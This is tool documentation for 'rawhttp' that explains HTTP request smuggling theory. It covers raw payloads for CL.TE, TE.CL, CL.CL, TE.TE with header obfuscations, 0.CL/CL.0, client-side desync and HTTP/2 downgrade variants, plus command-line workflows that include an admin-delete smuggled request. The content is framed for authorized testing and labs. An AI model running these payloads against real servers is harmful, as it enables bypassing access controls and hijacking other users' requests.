# rawhttp — HTTP Request Smuggling

Theory, payload anatomy, and how to drive and confirm a desync with rawhttp.

> **Authorization.** Everything here is for hosts you own or are explicitly
> authorized to test — your own lab or the
> [PortSwigger Web Security Academy](https://portswigger.net/web-security/request-smuggling)
> labs. Sending these payloads at systems without authorization is illegal.

---

## Why smuggling is possible

Most real deployments chain an HTTP **front-end** (CDN, load balancer, reverse
proxy) in front of a **back-end** application server, reusing a single TCP
connection to the back-end for many client requests. Both must agree on
exactly where one request ends and the next begins.

HTTP/1.1 gives two ways to state a message body's length:

- **`Content-Length`** — an exact byte count.
- **`Transfer-Encoding: chunked`** — a series of hex-sized chunks ending with
  a `0`-sized chunk.

The spec says if **both** are present, `Transfer-Encoding` wins and
`Content-Length` must be ignored (and duplicate `Content-Length` is invalid).
When the front-end and back-end resolve an **ambiguous** message differently,
they disagree on the boundary. The leftover bytes the back-end didn't consume
get prepended to the **next** client's request on that reused connection —
that prefix is *smuggled*.

The whole game is crafting one request that the two servers frame two
different ways. rawhttp helps by sending your bytes **exactly** — no library
in the middle "helpfully" normalizing duplicate or conflicting length headers
away.

---

## The techniques

rawhttp generates several classic shapes. In each, **CL** = the server that
honors `Content-Length`, **TE** = the server that honors `Transfer-Encoding`,
**0** = the server that sees no body at all (treats the body as length 0);
the name is `front.back`.

### CL.TE — front-end uses Content-Length, back-end uses Transfer-Encoding

The front-end reads `Content-Length` bytes and forwards them all. The back-end
sees `Transfer-Encoding: chunked`, reads the terminating `0`-chunk, and
**stops early** — leaving the trailing bytes buffered as the start of the next
request.

```
POST / HTTP/1.1
Host: victim
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

- Front-end (CL=13) forwards the whole body: `0\r\n\r\nSMUGGLED`.
- Back-end (TE) sees the `0`-chunk, ends the request there, and treats
  `SMUGGLED` as the beginning of the next request on the connection.

`rawhttp` builder (`build_cl_te`), default `--cl1` =
`len("0\r\n\r\n") + len(smuggled)`:

```
POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: {cl}\r\n
Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n{smuggled}
```

### TE.CL — front-end uses Transfer-Encoding, back-end uses Content-Length

Mirror image. The front-end processes the whole chunked body; the back-end
honors `Content-Length` and reads only that many bytes — just enough to
consume the chunk-size line — leaving the rest as the next request.

```
POST / HTTP/1.1
Host: victim
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

- Front-end (TE) reads the `8`-sized chunk `SMUGGLED`, then the `0`-chunk — a
  complete body.
- Back-end (CL=3) reads only `8\r\n` (3 bytes) and stops, so
  `SMUGGLED\r\n0\r\n\r\n` starts the next request.

`rawhttp` builder (`build_te_cl`), default `--cl1` = length of the
`{hex_len}\r\n` line, `hex_len` = hex of `len(smuggled)`:

```
POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: {cl}\r\n
Transfer-Encoding: chunked\r\n\r\n{hex_len}\r\n{smuggled}\r\n0\r\n\r\n
```

> The terminating chunk is the ASCII digit `0` (`0x30`) followed by
> `\r\n\r\n`. (An early rawhttp bug emitted a NUL byte here instead, which
> silently neutered TE.CL — fixed; regression-tested byte-for-byte against
> the reference.)

### CL.CL — two Content-Length headers

Both servers honor `Content-Length`, but the request carries **two** of them.
If the front-end trusts the first and the back-end the second (or vice-versa),
they disagree. rawhttp emits both with the **same, correct** value by default —
the attack only does something once you override one to disagree:

```
POST / HTTP/1.1
Host: victim
Content-Length: 6
Content-Length: 5

smuggledX
```

`rawhttp` builder (`build_cl_cl`); override with `--cl1` / `--cl2`:

```
POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: {cl1}\r\n
Content-Length: {cl2}\r\n\r\n{smuggled}
```

The builders never invent a mismatch for you — both lengths are independently
overridable so the disagreement is always something you chose and can reason
about.

### TE.TE — duel of two Transfer-Encoding parsers

Here **both** ends prefer `Transfer-Encoding` over `Content-Length`. A plain
chunked body won't desync them — they agree. The opening is that real-world
parsers disagree on what counts as a *valid* TE header. Send one clean
`Transfer-Encoding: chunked` **and** one deliberately malformed TE header: the
end that still accepts the malformed line stays in chunked mode, the end that
rejects it falls back to the (short) `Content-Length` and reads only the
chunk-size line — leaving the rest dangling. It is TE.CL in shape, but the
*mechanism* is a TE-parsing discrepancy rather than a CL/TE split:

```
POST / HTTP/1.1
Host: victim
Content-Length: 3
Transfer-Encoding: chunked
Transfer-Encoding: x        <- obfuscated line (varies by --te-obfs)

8
SMUGGLED
0

```

No single obfuscation works everywhere — the attacker's job is to try them one
at a time until a front/back pair disagrees. `rawhttp` builder (`build_te_te`);
`--te-obfs NAME` selects how the second TE header is written (enum order is the
recommended try order):

| `--te-obfs` | Obfuscated header bytes |
|-------------|--------------------------|
| `dupe` (default) | `Transfer-Encoding: x` (bogus value) |
| `space-colon` | `Transfer-Encoding : chunked` (space before colon) |
| `tab` | `Transfer-Encoding:\tchunked` (tab after colon) |
| `leading-space` | ` Transfer-Encoding: chunked` (line folded under a space) |
| `vert-tab` | `Transfer-Encoding:\x0bchunked` (vertical tab in value) |
| `bad-value` | `Transfer-Encoding: chunkedX` (trailing junk) |
| `nl` | `Transfer-Encoding:\nchunked` (bare LF in value) |
| `cr` | `Transfer-Encoding:\rchunked` (bare CR in value) |

Default `--cl1` is the same as TE.CL (just enough to consume the `{hex_len}\r\n`
chunk-size line); override with `--cl1` for boundary testing.

### 0.CL — front-end sees no body, back-end uses Content-Length

The mirror image of CL.0. The front-end concludes the request has **no body**
(length 0) — it ignores `Content-Length` and forwards just the headers, then
treats whatever arrives next on the connection as a brand-new request. The
back-end honors `Content-Length` and reads that many bytes as the body,
swallowing the front-end's *next* forwarded request (the victim's, or your own
`--probe`) into this request's body.

```
POST / HTTP/1.1
Host: victim
Content-Length: 8

SMUGGLED
```

The bytes are a plain POST with one `Content-Length` and `SMUGGLED` as the
body. rawhttp can't *make* the front-end ignore `Content-Length` — that is a
property of the target endpoint (specific routes, early responses, a stripped
body) — so the builder (`build_0_cl`) just emits the canonical shape and leaves
confirmation to `--probe`/`--timing`.

Default `--cl1` matches `--smuggled` exactly. The classic timing-based 0.CL
tell is a `--cl1` **larger** than the body: the back-end blocks waiting for
bytes the front-end never sends, so a vulnerable chain **hangs** where a normal
one answers instantly.

```
# timing probe: advertise 100 body bytes, send 8 — watch for the hang
rawhttp --smuggle 0.cl --target victim.lab:80 --cl1 100 --timing
```

### CL.0 — front-end uses Content-Length, back-end sees no body

The mirror image of 0.CL. The front-end honors `Content-Length` and forwards
the whole body to the back-end. The back-end **ignores** `Content-Length` —
it concludes the request has no body (common on routes that don't expect one,
e.g. a `GET`-style endpoint) — so it parses the forwarded body as a **fresh
request** and answers it.

```
POST / HTTP/1.1
Host: victim
Content-Length: 32

GET /admin HTTP/1.1
Host: x

```

Byte-for-byte the same shape as 0.CL; what differs is which end drops the body
and how you confirm. CL.0 is **self-contained**: `--smuggled` is a complete
request the back-end runs, so its response (or `--probe`'s) carries the proof.
The builder is `build_cl_0`; the default `Content-Length` forwards exactly
`--smuggled`, override with `--cl1` for boundary testing.

```sh
rawhttp --smuggle cl.0 --target victim.lab:80 \
        --smuggled $'GET /admin HTTP/1.1\r\nHost: app.internal\r\n\r\n' --probe
```

---

## CSD — client-side desync (`--csd`)

Everything above needs a **two-server chain**: a front-end and a back-end whose
parsers disagree. A **client-side desync** (James Kettle, *Browser-Powered
Desync Attacks*, 2022) drops that requirement — it works against a **single**
server, which is what makes it exploitable straight from a victim's browser.

The conditions are:

1. the server **ignores the body** on some endpoint — a redirect, a static
   file, a 404, an `OPTIONS`, any handler that answers off the headers alone
   and never reads the body; **and**
2. it **keeps the connection open** afterwards (HTTP/1.1 keep-alive).

The ignored body is left sitting in the socket buffer and prefixes the **next**
request on that connection. In the real attack that next request is one the
victim's browser makes (`fetch(url, {mode:'no-cors', keepalive:true})` or a
navigation) — so the desync poisons the victim's **own** connection to the
server, with no proxy in the middle.

The wire shape is a CL.0 with an explicit keep-alive, so the server cannot
quietly close the socket out from under the attack:

```
POST / HTTP/1.1
Host: victim
Connection: keep-alive
Content-Length: 8

SMUGGLED
```

`rawhttp --csd` confirms it the way a browser would prove it, and — unlike
`--smuggle`, which only dumps bytes — reports a **verdict** automatically:

1. **baseline** — send a plain follow-up `GET` **alone** on a clean connection,
   and record its response;
2. **poisoned** — send the keep-alive poison `POST` + the **same** follow-up
   back-to-back on **one** connection.

A healthy server answers both, so the poisoned stream holds one more response
than the baseline and its last response matches the follow-up's own. A
vulnerable server answers the poison, then the leaked body either **swallows**
the follow-up (fewer responses) or **corrupts** it into a different response
(the request line becomes `SMUGGLEDGET /… → 400/501`). Either is reported as
`vulnerable`. An inert marker is enough to see the leak; pass a full request as
`--smuggled` for a working PoC. The builder is `rh_csd_build`; the comparison is
`rh_csd_analyze`.

```sh
# detect: poison / is often wrong — pick a body-ignoring endpoint
rawhttp --csd --target victim.lab:80 --path /redirect

# timing tell: oversized Content-Length makes the server hang for the missing bytes
rawhttp --csd --target victim.lab:80 --path /redirect --cl1 100 --timing

# PoC: leak a complete request; its response lands on the follow-up (probe /)
rawhttp --csd --target victim.lab:80 --path /redirect \
        --smuggled $'GET /404 HTTP/1.1\r\nX-Ignore: x' --probe-path /
```

### Pause-based CL.0 (`--pause`)

Some servers do **not** desync when the whole request arrives in one burst, but **do**
when there is a gap between the head and the body. The server acts on the request head
alone — a header-triggered redirect or error, or simply its own read timeout — and emits
a response **before** the announced body arrives. The body is then left on the connection
as the start of the next request: a CL.0 that only the pause unlocks.

`--pause MS` splits the poison request, sends the head, waits `MS` collecting anything the
server sends during the gap, then sends the rest. **An early response during the pause is
the definitive tell** — the server answered the head before it had the body:

```
--- CSD (pause-based) verdict: vulnerable ---
    baseline: 1 response(s), status 200
    during pause: 1 response(s), status 301
    after rest: 0 response(s), last status -1 (clean would be 2, status 200)
    the server answered the head BEFORE the body - pause-based CL.0 desync.
```

By default the split falls just after the head (`\r\n\r\n`); `--pause-at N` moves it to an
arbitrary byte offset for servers that desync mid-body. If the pause stays silent, the
verdict falls back to the normal baseline-vs-follow-up comparison, so an ordinary CL.0 is
still caught.

```sh
# pause-based detection: wait 500ms after the head for an early response
rawhttp --csd --target victim.lab:80 --path /redirect --pause 500

# split 40 bytes in instead of after the head
rawhttp --csd --target victim.lab:80 --path /redirect --pause 500 --pause-at 40
```

The split-send is `rh_raw_send_paused`; the early-response check is `rh_csd_analyze_pause`.

---

## Confirming a desync (`--probe`)

The smuggling request's **own** response usually looks normal — the evidence
is what happens to the **next** request on the connection. `--probe` sends a
plain follow-up immediately after, on the same connection:

```
GET /rawhttp-probe HTTP/1.1
Host: {host}
Connection: close

```

Then rawhttp dumps the **combined** byte stream. Read it for the tells:

- A response that answers something **other** than `/rawhttp-probe` (your
  smuggled prefix got prepended to it).
- An **extra** or **missing** response, or two responses where you expected
  one.
- A `4xx`/`5xx` where the probe alone would succeed.

Firing the pair back-to-back (no wait between) is deliberate — a desync is far
more visible in a fast-fired pair than a politely spaced one, and there is no
reliable protocol-framed moment to wait for in raw mode anyway.

### Timing as a second signal (`--timing`)

Some desyncs leave the back-end **blocking**, waiting for more of a request
that never comes. A suspiciously large **TTFB** (time-to-first-byte) is a
strong hint even when the body looks unremarkable. `--timing` reports it.
(Note: in raw/smuggle mode `total` includes the fixed 2 s idle-timeout wait,
so lean on **TTFB**, not `total`, there.)

---

## Workflow

```sh
# 1. Baseline: what does a normal request to this path look like?
rawhttp http://victim.lab/ --timing

# 2. Try each technique with a probe + timing
rawhttp --smuggle cl.te --target victim.lab:80 --probe --timing
rawhttp --smuggle te.cl --target victim.lab:80 --probe --timing
rawhttp --smuggle cl.cl --target victim.lab:80 --cl1 6 --cl2 5 --probe --timing
rawhttp --smuggle 0.cl --target victim.lab:80 --cl1 100 --timing
rawhttp --smuggle cl.0 --target victim.lab:80 --probe

# 3. Inspect the exact bytes through Burp
rawhttp --proxy 127.0.0.1:8080 --smuggle cl.te --target victim.lab:80 --probe

# 4. Tune: real path, real vhost, a distinctive smuggled prefix
rawhttp --smuggle te.cl --target victim.lab:80 \
        --path /admin --smuggle-host app.internal \
        --smuggled 'GET /admin/delete?user=carlos HTTP/1.1\r\nX: '
```

For fully hand-crafted payloads beyond the three generators, drop to
[raw mode](USAGE.md#2-raw-mode) with `--raw`/`--raw2`, which sends arbitrary
bytes and a second request on the same connection.

Ready-made reference payloads (byte-for-byte matching PortSwigger's) live in
[`examples/`](../examples/).

---

## Reading the hex dump

Before sending, rawhttp prints a hex+ASCII dump of the exact payload:

```
--- cl.te payload, sending 97 bytes to victim.lab:80 ---
00000000  50 4f 53 54 20 2f 20 48  54 54 50 2f 31 2e 31 0d  |POST / HTTP/1.1.|
...
```

Verify the length-header values and the `\r\n` (`0d 0a`) boundaries are
exactly what you intend — the dump is there so you never have to trust the
tool blind.

---

## HTTP/2 downgrade desync

The four techniques above are HTTP/1.1-on-HTTP/1.1. HTTP/2 closes the classic
hole: every message is carried in length-prefixed frames, so there is no
`Content-Length` vs `Transfer-Encoding` ambiguity to exploit *within* an H2
connection. The ambiguity comes back the moment an HTTP/2 front-end **downgrades**
to HTTP/1.1 to talk to a back-end — it serializes your H2 request into HTTP/1.1
text, and any length/framing metadata it copies across can contradict the bytes
it actually forwards.

rawhttp reaches this seam with `--h2smuggle` (and the lower-level `--h2`
client). It sends a deliberately non-conforming H2 request: HPACK with literal,
never-Huffman names so **any** bytes survive into the header block.

| Technique | What rawhttp sends over H2 | What the downgraded HTTP/1.1 looks like | Why it desyncs |
|-----------|----------------------------|------------------------------------------|----------------|
| **H2.CL** | a DATA body of N bytes **plus** `content-length: N-1` | `Content-Length: N-1` then N body bytes | Back-end reads only `N-1` bytes; the last byte(s) begin the next request. |
| **H2.TE** | `transfer-encoding: chunked` and a chunked-shaped body | `Transfer-Encoding: chunked` + chunks | H2 forbids `transfer-encoding`; a front-end that forwards it instead of stripping it makes the back-end chunk-decode, while the front-end used H2 framing. |
| **H2.CRLF** | a header whose **value** contains `\r\n<smuggled>` | the value splits across the line → an extra header/request line | H2 values are binary and may hold CR/LF; a front-end that writes `name: value\r\n` naively injects your bytes as structure. |

A conforming H2 stack refuses all three (it lowercases names, rejects
`transfer-encoding`, rejects CR/LF in values). That refusal is the point of
rolling our own: the front-ends worth testing are precisely the ones that are
*more* permissive than the spec on the client side and naive on the downgrade
side.

**Confirming.** There is no same-connection `--probe` here (a second H2 request
is just another multiplexed stream, not a reused HTTP/1.1 socket). Confirmation
is behavioral — read the per-frame trace on stderr and the back-end's answer:

- a `400`/`421`/`502` where a clean request would succeed,
- a `RST_STREAM` or `GOAWAY` (the front-end choked re-serializing),
- or a **hang** — the back-end is still waiting for body bytes that the framing
  promised but never arrived. Pair with `--timeout` and `--timing`; a stalled
  TTFB is the classic tell.

```sh
rawhttp --h2smuggle cl --target victim.lab:443 --path / --timeout 5000 --timing \
        --smuggled $'GET /admin HTTP/1.1\r\nX-Ignore: x'
```

See [docs/USAGE.md §6](USAGE.md#6-http2-client--downgrade-smuggling) for the
full flag set.

---

## References

- PortSwigger — [HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
  (theory + labs).
- PortSwigger — [HTTP/2 request smuggling](https://portswigger.net/web-security/request-smuggling/advanced)
  (H2.CL / H2.TE / CRLF-injection downgrade attacks).
- RFC 7230 §3.3.3 — message body length precedence and the ambiguity rules
  this all hinges on.
- RFC 9113 §8.2.1 — HTTP/2 request malformation / what a conforming stack must
  reject (and these front-ends do not).
- RFC 7541 — HPACK (header compression / Huffman), implemented in `src/h2.c`.
